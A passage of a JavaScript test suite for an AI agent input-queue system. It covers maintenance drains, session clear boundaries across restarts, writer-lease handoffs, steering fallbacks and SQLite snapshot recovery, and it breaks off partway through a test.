  const h = createHarness({ readSession: archivedRestoreReadSession(),
    restoreArchivedSessionForSend: taskRestore.restoreArchivedSessionForSend });
  t.after(() => h.queue.dispose());
  await h.queue.enqueue(id, { clientId: 'restore-open', text: 'continue' }, undefined, {});
  await waitFor(() => h.maker.getSession(id)?.sent.length === 1);
  const row = await unitDatabase.queryOne('SELECT status FROM sessions WHERE id = ?', [id]);
  assert.deepEqual([row.status, published.length, h.maker.getSession(id).sent], ['active', 1, ['continue']]);
});

test('maintenance holds the next claim until the admitted snapshot is durable and dispatches the original work once after reopening SQLite', { timeout: 10000 }, async t => {
  const database = await recoveryDatabase(t);
  const writing = Promise.withResolvers();
  const release = Promise.withResolvers();
  const sent = Promise.withResolvers();
  const job = 'maintenance-queue';
  await database.createTask(job);
  const sources = idleMaintenanceSources();
  const gate = createMaintenanceDrain({ ...sources, turn: () => h.queue.maintenanceTurns([]),
    'queue-write': () => h.queue.maintenanceWrites() }, () => h.queue.wakeAfterMaintenance());
  const h = createHarness({ maintenance: gate, loadQueueSnapshot: loadAgentInputQueueSnapshotState,
    async persistQueueSnapshot(id, items, ...markers) {
      if (items.some(item => item.clientId === 'original')) {
        writing.resolve();
        await release.promise;
      }
      await saveAgentInputQueueSnapshot(id, items, ...markers);
    },
  });

  t.after(h.maker.onSent(() => { if (h.maker.getSession(job)?.sent.includes('original')) sent.resolve(); }));
  await enqueue(h, job, { clientId: 'active', text: 'active' });
  const original = h.queue.enqueue(job, { clientId: 'original', text: 'original' });
  await writing.promise;
  const owner = new AbortController();
  t.after(() => { release.resolve(); owner.abort(); });
  const attempt = gate.prepare(owner.signal);
  assert.throws(() => h.queue.orcaCoordinator().enqueue(job, { clientId: 'internal', text: 'internal' }), /MAINTENANCE_RETRY/);
  assert.ok(attempt.blockers.some(b => b.category === 'queue-write' && b.count > 0));
  const late = { clientId: 'late', text: 'unsent text', files: [{ name: 'report.txt' }] };
  await assert.rejects(h.queue.enqueue(job, late), /MAINTENANCE_RETRY/);
  assert.deepEqual(late.files, [{ name: 'report.txt' }]);
  release.resolve();
  await original;
  await h.queue.enqueue(job, { clientId: 'original', text: 'duplicate' });
  h.maker.getSession(job).emit({ type: 'done', data: {} });
  assert.equal(await Promise.race([attempt.result, sent.promise.then(() => 'dispatched')]), 'drained');
  assert.deepEqual(h.maker.getSession(job).sent, ['active']);
  assert.equal(attempt.commitIfDrained(() => true), true);
  await h.queue.dispose();
  const reader = new Database(database.db.name);
  const previous = getCurrentDbClientSnapshot();
  setCurrentDbClient({ drizzle: drizzle(reader) }, 'owner-recovery');
  const restarted = createHarness({ persistQueueSnapshot: saveAgentInputQueueSnapshot,
    loadQueueSnapshot: loadAgentInputQueueSnapshotState });
  try {
    await restarted.queue.ensureQueueRestored(job);
    assert.deepEqual(restarted.queue.projection(job).pendingQueue.map(item => item.clientId), ['original']);
    const dispatch = Promise.withResolvers();
    const off = restarted.maker.onSent(dispatch.resolve);
    assert.equal(restarted.queue.resumeRestoredQueueForStartup(job), true);
    await dispatch.promise;
    off();
    assert.deepEqual(restarted.maker.getSession(job).sent, ['original']);
  } finally {
    await restarted.queue.dispose();
    setCurrentDbClient(previous.client, previous.userId);
    reader.close();
  }
});

test('maintenance refuses an input prepared before the fence even if admission reopened during preparation', { timeout: 10000 }, async t => {
  const reading = Promise.withResolvers();
  const resume = Promise.withResolvers();
  const gate = createMaintenanceDrain(idleMaintenanceSources(), () => {});
  const h = createHarness({ maintenance: gate, async readSession(id) {
    reading.resolve();
    await resume.promise;
    return { id, status: 'active', agentKind: 'claude-code', workingDir: '/tmp' };
  } });
  t.after(() => h.queue.dispose());
  const late = h.queue.enqueue('maintenance-preparing', { clientId: 'stale', text: 'draft' });
  await reading.promise;
  const scope = new AbortController();
  const fence = gate.prepare(scope.signal);
  assert.equal(await fence.result, 'drained');
  scope.abort();
  resume.resolve();
  await assert.rejects(late, /MAINTENANCE_RETRY/);
  assert.equal(h.persisted.length, 0);
  assert.equal(h.queue.hasQueuedItems('maintenance-preparing'), false);
});

test('handoff with delivery="steer" steers an active Host turn and falls back to queue when unsupported', { timeout: 10000 }, async t => {
  const id = 'handoff-steer-host';
  const h = createHarness();
  t.after(() => h.queue.dispose());
  await enqueue(h, id, { clientId: 'initial', text: 'start working' });
  await waitFor(() => h.queue.orcaCoordinator().hasActiveDispatchedTurn(id));
  const session = h.maker.getSession(id);
  assert.equal(session.isTurnRunning(), true);

  const steered = await h.queue.enqueue(id, { clientId: 'steer-1', text: 'correct course now' }, {
    delivery: 'steer',
    autoReviewUserText: 'correct course now',
    resumeWithStoredPermissionMode: true,
    validateTarget: async () => ({
      ok: true,
      agentKind: 'claude-code',
      wakeKind: 'queued',
      targetTitle: 'Active',
      targetLastUserSendAt: null,
    }),
    taskActionDeliveryGuard: async () => {},
  });
  assert.deepEqual(steered, {
    ok: true,
    agentKind: 'claude-code',
    wakeKind: 'steered',
    queuedMessageId: 'steer-1',
    targetTitle: 'Active',
    targetLastUserSendAt: null,
  });
  assert.ok(session.sent.some(entry => entry.includes('correct course now')));
  assert.deepEqual(h.queue.projection(id).pendingQueue, []);

  session.capabilities.sameTurnSteer = { supported: false };
  const deadline = Date.now() + 60_000;
  const fallback = await h.queue.enqueue(id, { clientId: 'steer-2', text: 'fallback when unsupported' }, {
    delivery: 'steer',
    expiresAtMs: deadline,
    autoReviewUserText: 'fallback when unsupported',
    resumeWithStoredPermissionMode: true,
    validateTarget: async () => ({
      ok: true,
      agentKind: 'claude-code',
      wakeKind: 'queued',
      targetTitle: 'Active',
      targetLastUserSendAt: null,
    }),
    taskActionDeliveryGuard: async () => {},
  });
  assert.deepEqual(fallback, {
    ok: true,
    agentKind: 'claude-code',
    wakeKind: 'queued',
    queuedMessageId: 'steer-2',
    steerFallbackReason: 'STEER_UNSUPPORTED',
    targetTitle: 'Active',
    targetLastUserSendAt: null,
  });
  assert.deepEqual(h.queue.projection(id).pendingQueue.map(item => item.clientId), ['steer-2']);
  assert.equal(h.queue.projection(id).pendingQueue[0]?.expiresAtMs, deadline);
});

test('session writer clear cannot commit during a home change and succeeds after release', async t => {
  const id = 'writer-clear-transfer';
  const writer = { profile: 'test', assertCurrent() {} };
  const h = createHarness({ sessionControlAdmission: { profile: 'test', current: () => writer } });
  t.after(() => h.queue.dispose());
  await unitDatabase.exec("INSERT INTO sessions(id,source,status,created_at,updated_at,list_message_count) VALUES (?,'desktop','active',1,1,4)", [id]);
  const at = new Date(500).toISOString();
  const release = tryBeginSessionWrite(id, 'handover');
  try {
    await assert.rejects(h.queue.sessionControls().clearSession(id, at), /COMPANION_HOME_CHANGING/);
    assert.equal((await unitDatabase.queryOne('SELECT cleared_at FROM sessions WHERE id = ?', [id])).cleared_at, null);
  } finally { release(); }
  await h.queue.sessionControls().clearSession(id, at);
  assert.deepEqual(await unitDatabase.queryOne('SELECT cleared_at, list_message_count FROM sessions WHERE id = ?', [id]),
    { cleared_at: 500, list_message_count: null });
});

test('session writer clear survives a new queue reading the SQLite boundary', async t => {
  const id = 'writer-clear-restart';
  const at = Date.parse('2025-02-02T03:04:05.000Z');
  const writer = { profile: 'test', assertCurrent() {} };
  const options = {
    sessionControlAdmission: { profile: 'test', current: () => writer },
    loadQueueSnapshot: loadAgentInputQueueSnapshot,
    loadClearBoundary: async id => (await unitDatabase.queryOne('SELECT cleared_at FROM sessions WHERE id = ?', [id])).cleared_at,
  };
  const first = createHarness(options);
  await unitDatabase.exec("INSERT INTO sessions(id,source,status,created_at,updated_at) VALUES (?,'desktop','active',1,1)", [id]);
  try {
    await first.queue.sessionControls().clearSession(id, new Date(at).toISOString());
  } finally { await first.queue.dispose(); }
  const second = createHarness(options);
  t.after(() => second.queue.dispose());
  assert.equal(await options.loadClearBoundary(id), at);
  await assert.rejects(second.queue.assertRemoteInputControlBoundary(id, { expectedClearBoundaryMs: null }), /INPUT_CLEARED/);
  assert.equal((await second.queue.assertRemoteInputControlBoundary(id, { expectedClearBoundaryMs: at })).expectedClearBoundaryMs, at);
});

for (const clock of ['explicit', 'Host']) {
  test(`session writer clear distinguishes ${clock} requests across queue restart`, async t => {
    const id = 'writer-clear-clock-' + clock;
    const now = Date.parse('2025-02-02T03:04:05.000Z');
    t.mock.method(Date, 'now', () => now);
    const writer = { profile: 'test', assertCurrent() {} };
    const options = {
      sessionControlAdmission: { profile: 'test', current: () => writer },
      loadQueueSnapshot: loadAgentInputQueueSnapshot,
      persistQueueSnapshot: saveAgentInputQueueSnapshot,
      loadClearBoundary: async id => (await unitDatabase.queryOne('SELECT cleared_at FROM sessions WHERE id = ?', [id])).cleared_at,
    };
    const first = createHarness(options);
    await unitDatabase.exec("INSERT INTO sessions(id,source,status,created_at,updated_at) VALUES (?,'desktop','active',1,1)", [id]);
    const controls = first.queue.sessionControls();
    const coordinator = first.queue.orcaCoordinator();
    const stamp = ms => new Date(ms).toISOString();
    const fromController = at => runDeviceLinkInvokeContext({
      controllerDeviceId: 'phone', controllerPlatform: 'ios', channel: 'maker:input:clear-session',
    }, () => controls.clearSession(id, at));
    const finalBoundary = now + 1;
    try {
      if (clock === 'explicit') await fromController(stamp(now));
      else await controls.clearSession(id);
      assert.equal(await options.loadClearBoundary(id), now);
      coordinator.setExecutionPaused(id, true);
      await first.queue.enqueue(id, { clientId: 'after-first', text: 'new input' });
      const generation = coordinator.getGeneration(id);
      if (clock === 'explicit') {
        for (const replay of [now, now - 1]) {
          const result = await fromController(stamp(replay));
          assert.deepEqual(result.pendingQueue.map(item => item.clientId), ['after-first']);
          assert.deepEqual((await loadAgentInputQueueSnapshot(id)).map(item => item.clientId), ['after-first']);
          assert.equal(coordinator.getGeneration(id), generation);
          assert.equal(await options.loadClearBoundary(id), now);
        }
      }
      if (clock === 'explicit') {
        assert.deepEqual((await fromController(stamp(now))).pendingQueue.map(item => item.clientId), ['after-first']);
        await assert.rejects(fromController(stamp(now + 1000)), /ahead of the Host clock/);
        await controls.clearSession(id, stamp(finalBoundary));
      } else {
        await fromController();
      }
      assert.equal(await options.loadClearBoundary(id), finalBoundary);
      assert.equal(coordinator.getClearBoundaryMs(id), finalBoundary);
      assert.ok(coordinator.getGeneration(id) > generation);
      assert.deepEqual(first.queue.projection(id).pendingQueue, []);
      assert.deepEqual(await loadAgentInputQueueSnapshot(id), []);
    } finally { await first.queue.dispose(); }
    const restarted = createHarness(options);
    t.after(() => restarted.queue.dispose());
    await assert.rejects(restarted.queue.assertRemoteInputControlBoundary(id, { expectedClearBoundaryMs: now }), /INPUT_CLEARED/);
    const accepted = await restarted.queue.assertRemoteInputControlBoundary(id, { expectedClearBoundaryMs: finalBoundary });
    assert.equal(accepted.expectedClearBoundaryMs, finalBoundary);
  });
}

test('session writer clear compares replay times on each controller clock', async t => {
  const id = 'writer-clear-skew';
  const start = Date.parse('2025-02-02T03:04:05.000Z');
  let hostTime = start;
  t.mock.method(Date, 'now', () => hostTime);
  const writer = { profile: 'test', assertCurrent() {} };
  const options = {
    sessionControlAdmission: { profile: 'test', current: () => writer },
    loadQueueSnapshot: loadAgentInputQueueSnapshot,
    persistQueueSnapshot: saveAgentInputQueueSnapshot,
    loadClearBoundary: async id => (await unitDatabase.queryOne('SELECT cleared_at FROM sessions WHERE id = ?', [id])).cleared_at,
  };
  const clear = (queue, controllerDeviceId, ms) => runDeviceLinkInvokeContext({
    controllerDeviceId, controllerPlatform: 'ios', channel: 'maker:input:clear-session',
  }, () => queue.sessionControls().clearSession(id, new Date(ms).toISOString()));
  const pauseAndEnqueue = async (queue, clientId) => {
    queue.orcaCoordinator().setExecutionPaused(id, true);
    await queue.enqueue(id, { clientId, text: clientId });
  };
  const assertItems = async (queue, expected) => {
    assert.deepEqual(queue.projection(id).pendingQueue.map(item => item.clientId), expected);
    assert.deepEqual((await loadAgentInputQueueSnapshot(id)).map(item => item.clientId), expected);
  };
  const first = createHarness(options).queue;
  await unitDatabase.exec("INSERT INTO sessions(id,source,status,created_at,updated_at) VALUES (?,'desktop','active',1,1)", [id]);
  try {
    await clear(first, 'phone', start - 2000);
    assert.equal(await options.loadClearBoundary(id), start);
    await pauseAndEnqueue(first, 'between-clears');
    await assertItems(first, ['between-clears']);
    hostTime += 1000;
    await clear(first, 'phone', hostTime - 2000);
    await assertItems(first, []);
    assert.equal(await options.loadClearBoundary(id), hostTime);
  } finally { await first.dispose(); }
  const cold = createHarness(options).queue;
  t.after(() => cold.dispose());
  await assert.rejects(cold.assertRemoteInputControlBoundary(id, { expectedClearBoundaryMs: start }), /INPUT_CLEARED/);
  await pauseAndEnqueue(cold, 'after-second');
  for (const replay of [hostTime - 2000, start - 2000]) {
    await clear(cold, 'phone', replay);
    await assertItems(cold, ['after-second']);
    assert.equal(await options.loadClearBoundary(id), hostTime);
  }
  await clear(cold, 'tablet', start - 5000);
  await assertItems(cold, []);
  assert.equal(await options.loadClearBoundary(id), hostTime + 1);
  await pauseAndEnqueue(cold, 'after-tablet');
  await clear(cold, 'phone', hostTime - 2000);
  await assertItems(cold, ['after-tablet']);
});

test('session writer retirement at SQLite commit preserves the clear boundary and queued input', async t => {
  const id = 'writer-clear-retire';
  let active = true;
  const lease = { profile: 'test', assertCurrent() { if (!active) throw Error('writer retired'); } };
  const h = createHarness({ sessionControlAdmission: { profile: 'test', current: () => lease },
    persistQueueSnapshot: saveAgentInputQueueSnapshot, loadQueueSnapshot: loadAgentInputQueueSnapshot });
  t.after(() => h.queue.dispose());
  await unitDatabase.exec("INSERT INTO sessions(id,source,status,created_at,updated_at) VALUES (?,'desktop','active',1,1)", [id]);
  h.queue.orcaCoordinator().setExecutionPaused(id, true);
  await h.queue.enqueue(id, { clientId: 'keep', text: 'keep' });
  const withDb = unitDatabase.withMemberDatabase.bind(unitDatabase);
  let clearAttempts = 0;
  t.mock.method(unitDatabase, 'withMemberDatabase', operation => {
    if (++clearAttempts === 2) active = false;
    return withDb(operation);
  });
  await assert.rejects(h.queue.sessionControls().clearSession(id), /writer retired/);
  assert.equal((await unitDatabase.queryOne('SELECT cleared_at FROM sessions WHERE id = ?', [id])).cleared_at, null);
  assert.deepEqual((await loadAgentInputQueueSnapshot(id)).map(item => item.clientId), ['keep']);
  assert.equal(h.queue.orcaCoordinator().getClearBoundaryMs(id), null);
});

test('leased clear waits for the running turn and goal before clearing its boundary', async t => {
  const id = 'writer-clear-running';
  const lease = { profile: 'test', assertCurrent() {} };
  const abortStarted = Promise.withResolvers();
  const finishAbort = Promise.withResolvers();
  const finishGoalPause = Promise.withResolvers();
  const h = createHarness({ sessionControlAdmission: { profile: 'test', current: () => lease },
    beforeGoalStop: stoppedId => { assert.equal(stoppedId, id); return finishGoalPause.promise; } });
  t.after(() => h.queue.dispose());
  await unitDatabase.exec("INSERT INTO sessions(id,source,status,created_at,updated_at,sdk_session_id) VALUES (?,'desktop','active',1,1,'old-sdk')", [id]);
  await enqueue(h, id, { clientId: 'running', text: 'old turn' });
  const session = h.maker.getSession(id);
  assert.equal(session.isTurnRunning(), true);
  await h.queue.enqueue(id, { clientId: 'pending', text: 'must not dispatch' });
  const abort = session.abort.bind(session);
  t.mock.method(session, 'abort', async () => {
    abortStarted.resolve();
    await finishAbort.promise;
    await abort();
  });
  const readContext = () => unitDatabase.queryOne('SELECT cleared_at, sdk_session_id FROM sessions WHERE id = ?', [id]);
  const stamp = '2025-01-02T03:04:05.000Z';
  const clearing = h.queue.clearSession(id, stamp);
  try {
    await Promise.race([abortStarted.promise, clearing.then(() => assert.fail('clear completed without aborting'))]);
    assert.deepEqual(await readContext(), { cleared_at: null, sdk_session_id: 'old-sdk' });
    finishAbort.resolve();
    assert.deepEqual(await readContext(), { cleared_at: null, sdk_session_id: 'old-sdk' });
  } finally {
    finishAbort.resolve();
    finishGoalPause.resolve();
    await clearing;
  }
  assert.equal(session.aborted, 1);
  assert.equal(session.isTurnRunning(), false);
  assert.deepEqual(session.sent, ['old turn']);
  assert.deepEqual(h.queue.projection(id).pendingQueue, []);
  assert.deepEqual(await readContext(), { cleared_at: Date.parse(stamp), sdk_session_id: null });
  const nextTurn = Promise.withResolvers();
  t.after(h.maker.onSent(sentId => {
    if (sentId === id) nextTurn.resolve(h.maker.getSession(id));
  }));
  await h.queue.enqueue(id, { clientId: 'new', text: 'new turn' });
  const nextSession = await nextTurn.promise;
  const abortCount = nextSession.aborted;
  await h.queue.clearSession(id, stamp);
  assert.equal(nextSession.aborted, abortCount);
  assert.equal(nextSession.isTurnRunning(), true);
});

test('leased shared-task clear stops the turn without clearing the task context or queue', async t => {
  const id = 'writer-clear-shared';
  const lease = { profile: 'test', assertCurrent() {} };
  const h = createHarness({ sessionControlAdmission: { profile: 'test', current: () => lease } });
  t.after(() => h.queue.dispose());
  await unitDatabase.exec("INSERT INTO sessions(id,source,status,created_at,updated_at,sdk_session_id) VALUES (?,'desktop','active',1,1,'shared-sdk')", [id]);
  await enqueue(h, id, { clientId: 'running', text: 'old turn' });
  const session = h.maker.getSession(id);
  h.queue.orcaCoordinator().setExecutionPaused(id, true);
  await h.queue.enqueue(id, { clientId: 'keep', text: 'keep' });
  await runDeviceLinkInvokeContext({ controllerDeviceId: 'peer', channel: 'maker:input:clear-session',
    sharedTask: { author: { sessionId: id }, isCurrent: () => true, authorize: operation => operation === 'agent.stop' },
  }, () => h.queue.clearSession(id));
  assert.equal(session.aborted, 1);
  assert.deepEqual(h.queue.projection(id).pendingQueue.map(item => item.clientId), ['keep']);
  assert.deepEqual(await unitDatabase.queryOne('SELECT cleared_at, sdk_session_id FROM sessions WHERE id = ?', [id]),
    { cleared_at: null, sdk_session_id: 'shared-sdk' });
});

test('leased shared-task clear replays neither stop a newer turn nor clear the task', async t => {
  const id = 'writer-clear-shared-replay';
  const lease = { profile: 'test', assertCurrent() {} };
  const h = createHarness({ sessionControlAdmission: { profile: 'test', current: () => lease } });
  t.after(() => h.queue.dispose());
  await unitDatabase.exec("INSERT INTO sessions(id,source,status,created_at,updated_at,sdk_session_id) VALUES (?,'desktop','active',1,1,'shared-sdk')", [id]);
  const sharedClear = stamp => runDeviceLinkInvokeContext({ controllerDeviceId: 'peer', channel: 'maker:input:clear-session',
    sharedTask: { author: { sessionId: id }, isCurrent: () => true, authorize: operation => operation === 'agent.stop' },
  }, () => h.queue.clearSession(id, stamp));
  const turnStarted = () => {
    const sent = Promise.withResolvers();
    const off = h.maker.onSent(sentId => { if (sentId === id) sent.resolve(h.maker.getSession(id)); });
    t.after(off);
    return sent.promise;
  };
  const first = turnStarted();
  await h.queue.enqueue(id, { clientId: 'first', text: 'first turn' });
  const firstSession = await first;
  const stamp = '2025-01-02T03:04:05.000Z';
  const abort = firstSession.abort.bind(firstSession);
  const stampKey = 'session-clear:controller:' + createHash('sha256').update(JSON.stringify([id, 1, 'peer'])).digest('hex');
  let storedStampAtAbort;
  t.mock.method(firstSession, 'abort', async () => {
    storedStampAtAbort = (await unitDatabase.queryOne('SELECT value FROM migration_meta WHERE key = ?', [stampKey]))?.value;
    await abort();
  });
  await Promise.all([sharedClear(stamp), sharedClear(stamp)]);
  assert.equal(storedStampAtAbort, String(Date.parse(stamp)));
  assert.equal(firstSession.aborted, 1);
  assert.equal(firstSession.isTurnRunning(), false);
  h.queue.orcaCoordinator().setExecutionPaused(id, false);
  const next = turnStarted();
  await h.queue.enqueue(id, { clientId: 'second', text: 'second turn' });
  const nextSession = await next;
  const abortCount = nextSession.aborted;
  for (const replay of [stamp, '2025-01-02T03:04:04.000Z']) {
    await sharedClear(replay);
    assert.equal(nextSession.aborted, abortCount);
    assert.equal(nextSession.isTurnRunning(), true);
  }
  assert.deepEqual(await unitDatabase.queryOne('SELECT cleared_at, sdk_session_id FROM sessions WHERE id = ?', [id]),
    { cleared_at: null, sdk_session_id: 'shared-sdk' });
  await sharedClear('2025-01-02T03:04:06.000Z');
  assert.equal(nextSession.aborted, abortCount + 1);
  assert.equal(nextSession.isTurnRunning(), false);
  assert.deepEqual(await unitDatabase.queryOne('SELECT cleared_at, sdk_session_id FROM sessions WHERE id = ?', [id]),
    { cleared_at: null, sdk_session_id: 'shared-sdk' });
});

test('session writer clear advances the supplied boundary and invalidates old queue generations', async t => {
  const lease = { profile: 'test', assertCurrent() {} };
  const h = createHarness({ sessionControlAdmission: { profile: 'test', current: () => lease } });
  t.after(() => h.queue.dispose());
  const id = 'writer-clear';
  await unitDatabase.exec("INSERT INTO sessions(id,source,status,created_at,updated_at) VALUES (?,'desktop','active',1,1)", [id]);
  const coordinator = h.queue.orcaCoordinator();
  const generation = coordinator.getGeneration(id);
  const stamp = '2025-01-02T03:04:05.000Z';
  await h.queue.clearSession(id, stamp);
  assert.equal(coordinator.getClearBoundaryMs(id), Date.parse(stamp));
  assert.equal(coordinator.isGenerationCurrent(id, generation), false);
  await assert.rejects(h.queue.setHold(id, null, { expectedClearBoundaryMs: null }), /INPUT_CLEARED/);
  await h.queue.clearSession(id, '2024-01-02T03:04:05.000Z');
  assert.equal(coordinator.getClearBoundaryMs(id), Date.parse(stamp));
});

test('a successor queue edit waits for an in-flight committed snapshot and uses its own writer', async t => {
  const id = 'writer-snapshot-handoff';
  const makeLease = () => ({ profile: 'test', assertCurrent() {} });
  let lease = makeLease();
  let committed = [];
  const oldCommitted = Promise.withResolvers();
  const finishOldWrite = Promise.withResolvers();
  const h = createHarness({
    sessionControlAdmission: { profile: 'test', current: () => lease },
    persistQueueSnapshot: async (_id, rows, _stopped, _paused, beforeCommit) => {
      beforeCommit();
      committed = structuredClone(rows);
      if (rows[0]?.text === 'previous writer') {
        oldCommitted.resolve();
        await finishOldWrite.promise;
      }
    },
  });
  t.after(() => { finishOldWrite.resolve(); return h.queue.dispose(); });
  const coordinator = h.queue.orcaCoordinator();
  coordinator.setExecutionPaused(id, true);
  await h.queue.enqueue(id, { clientId: 'row', text: 'original' });
  coordinator.updateText(id, 'row', 'previous writer');
  await oldCommitted.promise;
  lease = makeLease();
  const edit = h.queue.updateText(id, 'row', 'successor');
  try {
    await new Promise(resolve => setImmediate(resolve));
    assert.equal(h.queue.projection(id).pendingQueue[0].text, 'previous writer');
  } finally {
    finishOldWrite.resolve();
    await edit;
  }
  assert.equal(committed[0].text, 'successor');
});

test('session writer resume rebuilds from committed input after the previous lease lost its write', async t => {
  const id = 'writer-recovery';
  const makeLease = () => ({ profile: 'test', assertCurrent() {} });
  let lease = makeLease();
  let committed = [];
  const written = [];
  let revoke = false;
  let revokeDuringRead = false;
  const h = createHarness({
    sessionControlAdmission: { profile: 'test', current: () => lease },
    loadQueueSnapshot: async () => {
      if (revokeDuringRead) { revokeDuringRead = false; lease = makeLease(); }
      return structuredClone(committed);
    },
    persistQueueSnapshot: async (_id, rows, _stopped, _paused, beforeCommit) => {
      if (revoke) { revoke = false; lease = makeLease(); }
      beforeCommit();
      committed = structuredClone(rows);
      written.push(rows.map(row => row.text));
    },
  });
  t.after(() => h.queue.dispose());
  const coordinator = h.queue.orcaCoordinator();
  coordinator.setExecutionPaused(id, true);
  await h.queue.enqueue(id, { clientId: 'saved', text: 'committed' });
  revoke = true;
  await assert.rejects(h.queue.updateText(id, 'saved', 'revoked'), /admission changed/);
  assert.deepEqual(committed.map(row => row.text), ['committed']);
  await assert.rejects(h.queue.updateText(id, 'saved', 'too early'), /admission changed/);
  assert.equal(h.queue.projection(id).pendingQueue[0].text, 'revoked');
  revokeDuringRead = true;
  await assert.rejects(h.queue.resume(id, { resumeExecution: false }), /admission changed/);
  assert.deepEqual(committed.map(row => row.text), ['committed']);
  const recovered = await h.queue.resume(id, { resumeExecution: false });
  assert.deepEqual(recovered.pendingQueue.map(row => row.text), ['committed']);
  assert.equal(recovered.error, null);
  await h.queue.updateText(id, 'saved', 'accepted');
  assert.deepEqual(committed.map(row => row.text), ['accepted']);
  assert.equal(written.flat().includes('revoked'), false);
});

test('successor updateContent, enqueue, durable remove, and queued steer wait for an in-flight previous writer snapshot', async t => {
  const makeLease = () => ({ profile: 'test', assertCurrent() {} });
  let lease = makeLease();
  let committed = [];
  let holdText = null;
  let oldCommitted = null;
  let finishOldWrite = null;
  const h = createHarness({
    sessionControlAdmission: { profile: 'test', current: () => lease },
    readSession: async id => ({
      id,
      workingDir: '/tmp',
      agentKind: 'claude-code',
      model: 'stored-model',
      providerId: 'xd',
      permissionMode: 'ask',
      planModeEnabled: false,
      status: 'active',
      ...(id === 'writer-handoff-durable-remove'
        ? { orcaRemoteLead: '{"leadDeviceId":"lead-device","leadSessionId":"lead-task","workerLabel":"w1"}' }
        : {}),
    }),
    persistQueueSnapshot: async (_id, rows, _stopped, _paused, beforeCommit) => {
      beforeCommit();
      committed = structuredClone(rows);
      if (holdText && rows.some(row => row.text === holdText)) {
        holdText = null;
        oldCommitted?.resolve();
        await finishOldWrite?.promise;
      }
    },
  });
  t.after(() => { finishOldWrite?.resolve(); return h.queue.dispose(); });
  const coordinator = h.queue.orcaCoordinator();

  const holdNextWrite = async (id, triggerText) => {
    oldCommitted = Promise.withResolvers();
    finishOldWrite = Promise.withResolvers();
    holdText = triggerText;
    coordinator.updateText(id, 'row', triggerText);
    await oldCommitted.promise;
    lease = makeLease();
  };

  const idUpdate = 'writer-handoff-update-content';
  coordinator.setExecutionPaused(idUpdate, true);
  await h.queue.enqueue(idUpdate, { clientId: 'row', text: 'original' });
  await holdNextWrite(idUpdate, 'previous-update-content');
  const updatePromise = h.queue.updateContent(idUpdate, 'row', { text: 'successor-content' });
  try {
    await new Promise(resolve => setImmediate(resolve));
    assert.equal(h.queue.projection(idUpdate).pendingQueue[0].text, 'previous-update-content');
  } finally {
    finishOldWrite.resolve();
    await updatePromise;
  }
  assert.equal(h.queue.projection(idUpdate).error, null);
  assert.deepEqual(committed.map(row => row.text), ['successor-content']);

  const idEnqueue = 'writer-handoff-enqueue';
  coordinator.setExecutionPaused(idEnqueue, true);
  await h.queue.enqueue(idEnqueue, { clientId: 'row', text: 'original' });
  await holdNextWrite(idEnqueue, 'previous-enqueue');
  const enqueuePromise = h.queue.enqueue(idEnqueue, { clientId: 'next', text: 'successor-enqueue' });
  try {
    await new Promise(resolve => setImmediate(resolve));
    assert.deepEqual(h.queue.projection(idEnqueue).pendingQueue.map(row => row.clientId), ['row']);
  } finally {
    finishOldWrite.resolve();
    await enqueuePromise;
  }
  assert.equal(h.queue.projection(idEnqueue).error, null);
  assert.deepEqual(committed.map(row => row.clientId), ['row', 'next']);

  const idRemove = 'writer-handoff-durable-remove';
  await unitDatabase.exec("INSERT INTO sessions(id,source,status,created_at,updated_at) VALUES (?,'desktop','active',1,1)", [idRemove]);
  coordinator.setExecutionPaused(idRemove, true);
  await h.queue.enqueue(idRemove, { clientId: 'row', text: 'original' });
  await holdNextWrite(idRemove, 'previous-remove');
  const removePromise = h.queue.remove(idRemove, 'row', { durableDelivery: true });
  try {
    await new Promise(resolve => setImmediate(resolve));
    assert.deepEqual(h.queue.projection(idRemove).pendingQueue.map(row => row.clientId), ['row']);
  } finally {
    finishOldWrite.resolve();
    await removePromise;
  }
  assert.equal(h.queue.projection(idRemove).error, null);
  assert.deepEqual(committed, []);

  const idSteer = 'writer-handoff-queued-steer';
  const turnStarted = Promise.withResolvers();
  const offSent = h.maker.onSent(sentId => { if (sentId === idSteer) turnStarted.resolve(); });
  t.after(offSent);
  await h.queue.enqueue(idSteer, { clientId: 'running', text: 'live turn' });
  await turnStarted.promise;
  await h.queue.enqueue(idSteer, { clientId: 'row', text: 'original' });
  await holdNextWrite(idSteer, 'previous-steer');
  const steerPromise = h.queue.steer(idSteer, { clientId: 'row', text: 'previous-steer' }, undefined, { removeFromQueue: true });
  try {
    await new Promise(resolve => setImmediate(resolve));
    assert.deepEqual(h.queue.projection(idSteer).pendingQueue.map(row => row.clientId), ['row']);
  } finally {
    finishOldWrite.resolve();
    assert.equal(await steerPromise, true);
  }
  assert.equal(h.queue.projection(idSteer).error, null);
  assert.deepEqual(committed, []);
});

test('successor updateContent, enqueue, durable remove, and queued steer reject before mutating memory or attachments when previous writer snapshot failed', async t => {
  const id = 'writer-dirty-direct-commands';
  const makeLease = () => ({ profile: 'test', assertCurrent() {} });
  let lease = makeLease();
  let committed = [];
  let revoke = false;
  let stagedAttachments = 0;
  const h = createHarness({
    sessionControlAdmission: { profile: 'test', current: () => lease },
    readSession: async sid => ({
      id: sid,
      workingDir: '/tmp',
      agentKind: 'claude-code',
      model: 'stored-model',
      providerId: 'xd',
      permissionMode: 'ask',
      planModeEnabled: false,
      status: 'active',
      orcaRemoteLead: '{"leadDeviceId":"lead-device","leadSessionId":"lead-task","workerLabel":"w1"}',
    }),
    loadQueueSnapshot: async () => structuredClone(committed),
    persistQueueSnapshot: async (_id, rows, _stopped, _paused, beforeCommit) => {
      if (revoke) { revoke = false; lease = makeLease(); }
      beforeCommit();
      committed = structuredClone(rows);
    },
    attachments: {
      stage: async (_sid, item) => { stagedAttachments += 1; return item; },
      collectRefs: () => new Set(),
      discardRefs: async () => {},
      prepareUserMessage: async (_sid, text) => text,
    },
  });
  t.after(() => h.queue.dispose());
  const coordinator = h.queue.orcaCoordinator();
  coordinator.setExecutionPaused(id, true);
  await h.queue.enqueue(id, { clientId: 'saved', text: 'committed' });
  stagedAttachments = 0;
  revoke = true;
  await assert.rejects(h.queue.updateText(id, 'saved', 'revoked'), /admission changed/);
  assert.deepEqual(committed.map(row => row.text), ['committed']);

  await assert.rejects(
    h.queue.updateContent(id, 'saved', { text: 'too early content' }),
    /admission changed|Resume the queue/,
  );
  assert.deepEqual(h.queue.projection(id).pendingQueue.map(row => row.text), ['revoked']);
  assert.equal(stagedAttachments, 0);

  await assert.rejects(
    h.queue.enqueue(id, { clientId: 'too-early', text: 'too early enqueue' }),
    /admission changed|Resume the queue/,
  );
